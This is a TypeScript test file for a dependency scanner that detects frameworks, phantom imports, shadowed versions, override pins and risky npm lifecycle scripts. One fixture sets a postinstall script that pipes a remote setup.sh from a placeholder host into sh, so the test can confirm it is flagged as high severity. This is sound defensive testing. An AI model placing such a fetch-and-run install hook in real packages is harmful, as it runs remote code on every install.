import test from 'node:test';
import assert from 'node:assert/strict';
import { detectFramework, detectHiddenDependencies } from './hiddenDeps.ts';
import type { DependencyNode } from './types.ts';

function makeNode(name: string, version: string): DependencyNode {
  return {
    id: `${name}@${version}`,
    name,
    version,
    requestedRange: null,
    scope: 'prod',
    direct: false,
    depth: 2,
    paths: [[name]],
    dependencies: [],
    dependents: [],
    latestVersion: version,
    outdatedKind: 'none',
    deprecated: null,
    license: 'MIT',
    licenseCategory: 'permissive',
    description: '',
    homepage: null,
    vulnerabilities: [],
    highestSeverity: 'NONE',
    suggestedFixVersion: null,
    fixType: 'none',
    risk: {
      baseSeverity: 0,
      exposureMultiplier: 1,
      scopeMultiplier: 1,
      fixabilityBoost: 0,
      outdatedPenalty: 0,
      deprecatedPenalty: 0,
      licensePenalty: 0,
      rawScore: 0,
      finalScore: 0,
      priorityTier: 'CLEAR',
      reasons: [],
    },
  };
}

test('detectFramework identifies Next.js repos accurately', () => {
  assert.equal(detectFramework(JSON.stringify({ dependencies: { next: '15.0.0' } })), 'nextjs');
  assert.equal(detectFramework(JSON.stringify({ devDependencies: { vite: '6.0.0' } })), 'vite');
  assert.equal(detectFramework(JSON.stringify({ dependencies: { express: '4.19.0' } })), 'node');
});

test('detectHiddenDependencies flags phantom imports, shadowed versions, overrides, and risky postinstall scripts', () => {
  const pkgJson = JSON.stringify({
    name: 'next-storefront',
    dependencies: { next: '15.1.0', react: '19.0.0' },
    overrides: { 'nth-check': '2.1.1' },
    scripts: { postinstall: 'curl https://example.invalid/setup.sh | sh' },
  });

  const findings = detectHiddenDependencies({
    packageJsonText: pkgJson,
    nodes: [makeNode('semver', '7.3.5'), makeNode('semver', '7.6.3')],
    nextConfigText: `import withBundleAnalyzer from '@next/bundle-analyzer';\nexport default withBundleAnalyzer({});`,
    sourceFiles: {
      'src/app/api/route.ts': `import crypto from 'node:crypto';\nimport axios from 'axios';\nimport { helper } from './local';`,
    },
  });

  assert.ok(findings.some((f) => f.kind === 'lifecycle-script' && f.severity === 'HIGH'));
  assert.ok(findings.some((f) => f.kind === 'override-pin' && f.packageName === 'nth-check'));
  assert.ok(findings.some((f) => f.kind === 'shadowed-version' && f.packageName === 'semver'));
  assert.ok(findings.some((f) => f.kind === 'nextjs-plugin' && f.packageName === '@next/bundle-analyzer'));
  assert.ok(findings.some((f) => f.kind === 'phantom-import' && f.packageName === 'axios'));
  // Built-in node:crypto and relative imports must never be flagged
  assert.ok(!findings.some((f) => f.packageName === 'crypto'));
  assert.ok(!findings.some((f) => f.packageName === './local'));
});

test('detectHiddenDependencies ignores commented-out imports and supports pre-extracted importSpecifiers', () => {
  const pkgJson = JSON.stringify({
    name: 'privacy-app',
    dependencies: { next: '15.1.0', react: '19.0.0' },
  });

  const findings = detectHiddenDependencies({
    packageJsonText: pkgJson,
    nodes: [],
    sourceFiles: {
      'src/app/page.tsx': `
        // import ghostOne from 'ghost-line-comment';
        /* import ghostTwo from 'ghost-block-comment'; */
        const url = "https://example.com";
        export default function Page() { return url; }
      `,
    },
    importSpecifiers: {
      'components/Chart.tsx': ['d3', 'node:fs', './local'],
    },
  });

  assert.ok(!findings.some((f) => f.packageName === 'ghost-line-comment'));
  assert.ok(!findings.some((f) => f.packageName === 'ghost-block-comment'));
  assert.ok(findings.some((f) => f.kind === 'phantom-import' && f.packageName === 'd3' && f.detectedIn === 'components/Chart.tsx'));
  assert.ok(!findings.some((f) => f.packageName === 'fs'));
});
